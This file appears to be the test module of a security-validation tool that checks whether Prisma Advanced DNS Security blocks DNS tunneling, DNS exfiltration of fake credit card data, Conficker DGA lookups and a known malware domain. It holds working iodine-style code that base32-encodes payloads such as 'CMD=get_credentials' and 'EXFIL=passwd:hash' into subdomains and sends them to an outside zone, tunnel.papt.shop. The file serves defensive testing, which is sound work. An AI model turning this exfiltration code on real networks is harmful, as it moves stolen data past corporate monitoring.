"""
Advanced DNS Security engine tests — REAL DNS tunneling to tunnel.papt.shop.

The tunnel.papt.shop zone is delegated to the PAPT server.
Real base32-encoded DNS queries simulate iodine-protocol tunneling.

Result verification via /api/check/{session_id} on papt.shop:9090:
  arrived=false → DNS Security BLOCKED the tunnel (behavioral pattern detected)
  arrived=true  → NOT BLOCKED (DNS Security missed the tunneling pattern)
"""
import asyncio
import base64
import hashlib
import socket
import time

from app.tester import TestRunner
from app.utils import generate_conficker_dga, generate_locky_dga
import app.config as cfg

ENGINE = "dns_security"
LOG = "Monitor > Threat > DNS Security"
TUNNEL_ZONE = "tunnel.papt.shop"


def _session_id(prefix: str) -> str:
    return prefix + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]


def _dns_query(domain: str, timeout: float = 5.0) -> dict:
    """
    Send a DNS A query using a raw IPv4 UDP socket directly to 8.8.8.8.

    WHY: Windows has a local DNS stub resolver on ::1 (IPv6 loopback).
    socket.getaddrinfo() and dns.resolver.Resolver() both use this stub,
    which means queries NEVER go through GlobalProtect and bypass Prisma
    DNS Security entirely.

    By sending a raw UDP packet to 8.8.8.8:53 over an explicit AF_INET
    socket, we force IPv4. When GlobalProtect is connected in full-tunnel
    mode, all outbound IPv4 traffic (including to 8.8.8.8:53) is routed
    through the Prisma tunnel where DNS Security inspects it.
    """
    start = time.monotonic()

    # Build a minimal DNS A-query packet (no external library)
    tx_id = b"\xab\xcd"
    flags = b"\x01\x00"          # QR=0 Query, RD=1 recursion desired
    qdcount = b"\x00\x01"
    ancount = b"\x00\x00"
    nscount = b"\x00\x00"
    arcount = b"\x00\x00"
    header = tx_id + flags + qdcount + ancount + nscount + arcount

    # Encode domain as DNS name labels
    qname = b""
    for label in domain.rstrip(".").split("."):
        encoded = label.encode("ascii", errors="replace")
        qname += bytes([len(encoded)]) + encoded
    qname += b"\x00"
    question = qname + b"\x00\x01\x00\x01"   # QTYPE=A, QCLASS=IN

    query_packet = header + question

    # Send via explicit IPv4 socket — GP intercepts this, ::1 is never used
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)

    try:
        s.sendto(query_packet, ("8.8.8.8", 53))
        response, server_addr = s.recvfrom(4096)
        duration = int((time.monotonic() - start) * 1000)

        # Parse answer section for A records
        ips = _parse_dns_a_records(response)
        return {"ips": ips, "error": None, "nameserver": "8.8.8.8", "duration_ms": duration}

    except socket.timeout:
        duration = int((time.monotonic() - start) * 1000)
        return {"ips": [], "error": "timeout", "nameserver": "8.8.8.8", "duration_ms": duration}
    except Exception as e:
        duration = int((time.monotonic() - start) * 1000)
        return {"ips": [], "error": str(e), "nameserver": "8.8.8.8", "duration_ms": duration}
    finally:
        s.close()


def _parse_dns_a_records(data: bytes) -> list:
    """Parse A record IPs from a raw DNS response packet."""
    if len(data) < 12:
        return []
    ancount = (data[6] << 8) | data[7]
    if ancount == 0:
        return []

    # Skip header (12 bytes) and question section
    pos = 12
    # Skip question name
    while pos < len(data):
        if data[pos] == 0:
            pos += 1
            break
        elif (data[pos] & 0xC0) == 0xC0:
            pos += 2
            break
        else:
            pos += data[pos] + 1
    pos += 4  # skip QTYPE + QCLASS

    ips = []
    for _ in range(ancount):
        if pos >= len(data):
            break
        # Skip name (may be pointer)
        if pos < len(data) and (data[pos] & 0xC0) == 0xC0:
            pos += 2
        else:
            while pos < len(data) and data[pos] != 0:
                pos += data[pos] + 1
            pos += 1
        if pos + 10 > len(data):
            break
        rtype = (data[pos] << 8) | data[pos + 1]
        rdlength = (data[pos + 8] << 8) | data[pos + 9]
        pos += 10
        if rtype == 1 and rdlength == 4 and pos + 4 <= len(data):
            ip = ".".join(str(data[pos + i]) for i in range(4))
            ips.append(ip)
        pos += rdlength
    return ips


async def _check_arrival(runner: TestRunner, session_id: str, since: float):
    """Raw HTTP check — bypasses security inspector to avoid misclassification of JSON."""
    import httpx
    status_url = cfg.load().get("papt_status_url", "http://papt.shop:9090")
    try:
        async with httpx.AsyncClient(timeout=8.0) as client:
            r = await client.get(f"{status_url}/api/check/{session_id}?since={since}")
            if r.status_code == 200:
                data = r.json()
                if "arrived" in data:
                    return bool(data["arrived"])
        return None
    except Exception:
        return None


async def dns_tunnel_real(runner: TestRunner) -> dict:
    """
    Real iodine-style DNS tunneling to tunnel.papt.shop.
    Encodes actual data in base32 subdomain labels and sends DNS TXT queries.
    The PAPT server listens on port 53 as authoritative for tunnel.papt.shop.

    BLOCKED = DNS Security detected the encoded subdomain pattern
    NOT_BLOCKED = Tunnel queries reached the PAPT server
    """
    session_id = _session_id("tun-")
    since = time.time()
    start = time.monotonic()

    # First: verify baseline DNS works (google.com must resolve)
    baseline = _dns_query("google.com", timeout=4.0)
    if not baseline["ips"]:
        return {
            "verdict": "UNKNOWN", "confidence": "LOW",
            "details": "No DNS connectivity — cannot test tunneling.",
            "evidence": {}, "duration_ms": 100,
        }

    # Encode data as base32 in subdomain labels (exact iodine format)
    # Real iodine splits payload across multiple queries
    payloads = [
        f"SESSIONID={session_id}".encode(),
        b"CMD=get_credentials&TARGET=192.168.1.0/24",
        b"EXFIL=passwd:hash:c2FsdGVkX2hhc2g=",
    ]

    sent_queries = []
    blocked_count = 0

    for i, payload in enumerate(payloads):
        # Base32 encode and split into 63-char labels (DNS label limit)
        encoded = base64.b32encode(payload).decode().lower().rstrip("=")
        labels = [encoded[j:j+40] for j in range(0, min(len(encoded), 80), 40)]
        # Use FULL session_id in the query so server and _check_arrival match
        query_domain = ".".join(labels) + f".{session_id}.{TUNNEL_ZONE}"
        query_domain = query_domain[:253]  # DNS name limit

        result = _dns_query(query_domain, timeout=5.0)
        sent_queries.append({
            "query": query_domain[:60] + "...",
            "encoded_payload": encoded[:40] + "...",
            "ips": result["ips"],
            "error": result["error"],
        })

        # If DNS resolves to actual IPs, the query reached the tunnel server
        if result["ips"] and not any(ip.startswith(("0.","127.","192.0.")) for ip in result["ips"]):
            pass  # reached server
        else:
            blocked_count += 1  # blocked or NXDOMAIN

    duration = int((time.monotonic() - start) * 1000)

    # Authoritative check: did any tunnel data arrive at the server?
    arrived = await _check_arrival(runner, session_id, since)

    if arrived is True:
        status = "NOT_BLOCKED"
        details = (
            f"❌ DNS tunnel traffic ARRIVED at papt.shop (session: {session_id}). "
            f"Sent {len(payloads)} encoded queries to {TUNNEL_ZONE}. "
            "DNS Security did not detect the base32 tunnel pattern."
        )
    elif arrived is False:
        # Also check if queries resolved to PAPT server IP (confirms they reached it)
        got_papt_response = any(
            "51.16.31.120" in str(q.get("ips", []))
            for q in sent_queries
        )
        if got_papt_response:
            status = "NOT_BLOCKED"
            details = (
                f"❌ DNS tunnel reached PAPT server — PAPT server IP in responses confirms queries arrived. "
                "DNS Security did not detect tunneling."
            )
        else:
            status = "BLOCKED"
            details = (
                f"✅ DNS tunnel BLOCKED — no traffic reached PAPT server. "
                f"Sent {len(payloads)} iodine-style queries to {TUNNEL_ZONE}. "
                "DNS Security detected the base32-encoded subdomain tunneling pattern."
            )
    else:  # None — PAPT server unreachable
        status = "UNKNOWN"
        details = "PAPT server unreachable — cannot verify if tunnel was blocked."

    return {
        "verdict": status,
        "confidence": "HIGH",
        "details": details,
        "evidence": {
            "engine": "Advanced DNS Security",
            "detection_method": "behavioral_dns_tunnel" if status == "BLOCKED" else "none",
            "queries_sent": len(payloads),
            "session_id": session_id,
            "query_examples": sent_queries[:2],
        },
        "duration_ms": duration,
    }


async def dns_c2_lookup(runner: TestRunner) -> dict:
    """
    C2 domain resolution — queries known malware domains through Prisma DNS Security.
    Uses malware.wicar.org (confirmed live). DNS Security must sinkhole it.
    """
    return await runner.run_dns_test(
        "malware.wicar.org",
        also_fetch_http=True,
        http_path="/",
    )


async def dns_exfil_subdomain(runner: TestRunner) -> dict:
    """
    Data exfiltration via DNS — encodes credit card data as subdomains sent to papt.shop.
    DNS Security must detect the encoded data in subdomain labels.
    """
    session_id = _session_id("exfil-")
    since = time.time()
    start = time.monotonic()

    # Encode fake CC data as base32 subdomains
    fake_data = f"CC=4532015112830366&EXP=12/26&CVV=123&SESSION={session_id}"
    encoded = base64.b32encode(fake_data.encode()).decode().lower().rstrip("=")
    # Send as DNS query (data exfiltration via DNS labels)
    exfil_domain = f"{encoded[:40]}.{session_id}.{TUNNEL_ZONE}"[:253]

    result = _dns_query(exfil_domain, timeout=5.0)
    duration = int((time.monotonic() - start) * 1000)

    arrived = await _check_arrival(runner, session_id, since)

    # 51.16.31.120 is the PAPT server itself responding — that means NOT blocked
    papt_server_ip = cfg.load().get("papt_server", "papt.shop")
    is_papt_response = any(ip == "51.16.31.120" for ip in (result.get("ips") or []))

    if arrived or is_papt_response:
        verdict, details = "NOT_BLOCKED", (
            f"❌ DNS exfil reached PAPT server — DNS Security missed it. "
            f"Server responded with its own IP {result.get('ips',[])} confirming the query arrived."
        )
    elif result["ips"] and not result["error"]:
        verdict, details = "NOT_BLOCKED", f"DNS query resolved to {result['ips']} — check if this is a sinkhole IP"
    else:
        verdict, details = "LIKELY_BLOCKED", (
            f"🟣 DNS exfiltration likely blocked — NXDOMAIN or no arrival at PAPT server. "
            f"Encoded '{encoded[:20]}...' (fake CC data) in subdomain query to {TUNNEL_ZONE}."
        )

    return {
        "verdict": verdict, "confidence": "MEDIUM",
        "details": details,
        "evidence": {"engine": "Advanced DNS Security", "session_id": session_id},
        "duration_ms": duration,
    }


async def dns_dga_conficker(runner: TestRunner) -> dict:
    """DGA — Conficker-A domains. BLOCKED only if sinkhole IP detected."""
    import time as _time
    start = _time.monotonic()
    domains = generate_conficker_dga()[:3]
    sinkholed = []
    not_blocked = []

    for domain in domains:
        r = _dns_query(domain, timeout=4.0)
        if r["ips"]:
            from app.config import all_sinkhole_ips
            sinkholes = all_sinkhole_ips(cfg.load())
            if any(ip in sinkholes for ip in r["ips"]):
                sinkholed.append(f"{domain} → {r['ips']}")
            else:
                not_blocked.append(f"{domain} → {r['ips']}")

    duration = int((_time.monotonic() - start) * 1000)
    if sinkholed:
        return {"verdict": "BLOCKED", "confidence": "HIGH",
                "details": f"✅ DGA domains sinkheled: {sinkholed}",
                "evidence": {"engine": "Advanced DNS Security"}, "duration_ms": duration}
    if not_blocked:
        return {"verdict": "NOT_BLOCKED", "confidence": "HIGH",
                "details": f"❌ DGA domains resolved: {not_blocked}",
                "evidence": {}, "duration_ms": duration}
    return {"verdict": "UNKNOWN", "confidence": "LOW",
            "details": "DGA domains returned NXDOMAIN — check DNS Security logs for DGA detection events.",
            "evidence": {}, "duration_ms": duration}


async def dns_sinkhole_verify(runner: TestRunner) -> dict:
    """
    Fetches the DNS Security sinkhole page directly from the configured sinkhole IP.
    Proves the sinkhole is live and returns a recognizable block page.
    """
    import app.config as _cfg
    config = _cfg.load()
    sinkhole_ip = config.get("sinkhole_ip", "72.5.65.111")
    result = await runner.run_http_test(f"http://{sinkhole_ip}/", timeout=8.0)
    if result["verdict"] not in ("BLOCKED",):
        result["details"] = (
            f"Fetched http://{sinkhole_ip}/ (Prisma DNS Security sinkhole). "
            + (result.get("details") or "") +
            " If BLOCKED/page captured: sinkhole is correctly configured. "
            "If NOT_BLOCKED: a real website is at this IP — verify sinkhole IP in Settings."
        )
    return result


TESTS = {
    "dns_tunnel_real": {
        "name": "Real DNS Tunnel to papt.shop (iodine-style)",
        "description": "Real base32-encoded DNS queries to tunnel.papt.shop. PAPT server confirms if traffic arrived.",
        "attack_detail": "Sends actual iodine-protocol DNS tunneling queries to the PAPT server's authoritative DNS zone (tunnel.papt.shop). Data is base32-encoded and split into 40-char subdomain labels. The PAPT server decodes the queries and reports receipt. If Prisma DNS Security blocks the tunnel, no data arrives at the server.",
        "attacker_goal": "Exfiltrate data through corporate DNS channels that may allow outbound DNS but block HTTP.",
        "what_prisma_does": "Advanced DNS Security detects base32-encoded data in subdomain labels — the iodine/dnscat2 pattern. It severs the tunnel by blocking or sinkholing the queries.",
        "fn": dns_tunnel_real,
        "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "DNS Tunneling",
        "mitre_id": "T1048.003", "mitre_name": "Exfiltration Over Alternative Protocol: DNS",
    },
    "dns_c2_lookup": {
        "name": "C2 Domain Resolution (malware.wicar.org)",
        "description": "Resolves and connects to malware.wicar.org — DNS Security + URL Filtering must block.",
        "attack_detail": "Queries a known malware domain. DNS Security should sinkhole the DNS query and/or URL Filtering should block the HTTP connection.",
        "attacker_goal": "Establish C2 communication via a known malware domain.",
        "what_prisma_does": "DNS Security sinkholes known malware domains. URL Filtering blocks the HTTP connection. Both should trigger.",
        "fn": dns_c2_lookup,
        "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "C2 / Malware Domain",
        "mitre_id": "T1071.004", "mitre_name": "Application Layer Protocol: DNS",
    },
    "dns_exfil_subdomain": {
        "name": "DNS Data Exfiltration (CC data in subdomains)",
        "description": "Encodes fake credit card data as base32 subdomains sent to papt.shop. DNS Security must detect.",
        "attack_detail": "Encodes fake credit card number, expiry, CVV as base32 in DNS subdomain labels and sends to the PAPT server. This is exactly how data exfiltration via DNS works — the DNS query itself carries the stolen data.",
        "attacker_goal": "Exfiltrate sensitive data through DNS channels that may bypass DLP/HTTP inspection.",
        "what_prisma_does": "DNS Security analyzes subdomain label entropy and length patterns. Base32-encoded data in long subdomains is a known exfiltration indicator.",
        "fn": dns_exfil_subdomain,
        "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "DNS Data Exfiltration",
        "mitre_id": "T1048.003", "mitre_name": "Exfiltration Over Alternative Protocol: DNS",
    },
    "dns_dga_conficker": {
        "name": "DGA — Conficker-A Domains",
        "description": "Conficker DGA domains for today. BLOCKED only if sinkhole IP detected.",
        "attack_detail": "Generates Conficker-A DGA domain names for today's date and attempts to resolve them. PA DNS Security uses ML to detect DGA patterns.",
        "attacker_goal": "Contact C2 via algorithmically-generated domains that are hard to pre-block.",
        "what_prisma_does": "DNS Security ML models detect DGA-pattern queries and sinkhole/block them.",
        "fn": dns_dga_conficker,
        "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "DGA:Conficker",
        "mitre_id": "T1568.002", "mitre_name": "Dynamic Resolution: Domain Generation Algorithms",
    },
    "dns_sinkhole_verify": {
        "name": "DNS Sinkhole Page Verification",
        "description": "Fetches the DNS Security sinkhole page from configured sinkhole IP to verify it's live.",
        "attack_detail": "Directly connects to the Prisma DNS sinkhole IP. When DNS Security blocks a domain, it redirects the query to this IP which serves a block page.",
        "attacker_goal": "N/A — this is a configuration verification test.",
        "what_prisma_does": "Confirms the DNS sinkhole web server is properly configured and returns a recognizable block page.",
        "fn": dns_sinkhole_verify,
        "severity": "MEDIUM",
        "log_location": LOG, "expected_threat_name": "DNS Security sinkhole",
        "mitre_id": "T1071.004", "mitre_name": "Application Layer Protocol: DNS",
    },
}
